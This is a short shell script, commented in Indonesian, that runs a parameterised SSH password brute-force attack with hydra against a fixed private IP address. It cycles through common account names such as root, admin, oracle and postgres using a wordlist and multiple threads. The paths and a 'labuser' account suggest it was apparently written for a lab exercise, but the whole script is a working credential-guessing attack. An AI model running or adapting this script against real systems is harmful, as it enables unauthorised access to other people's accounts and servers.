#!/bin/sh
# Brute force SSH berparameter. Env: ACCOUNTS (dipisah spasi), WORDLIST, THREADS.
T=172.30.0.10
ACCOUNTS=${ACCOUNTS:-"labuser admin root test oracle postgres"}
WORDLIST=${WORDLIST:-/lab/wordlist.txt}
THREADS=${THREADS:-16}
echo "brute force mulai $(date +%T) t=$THREADS akun=[$ACCOUNTS]"
for u in $ACCOUNTS; do
  hydra -l "$u" -P "$WORDLIST" -t "$THREADS" -W 1 -f "ssh://$T" 2>/dev/null || true
done
echo "brute force selesai $(date +%T)"
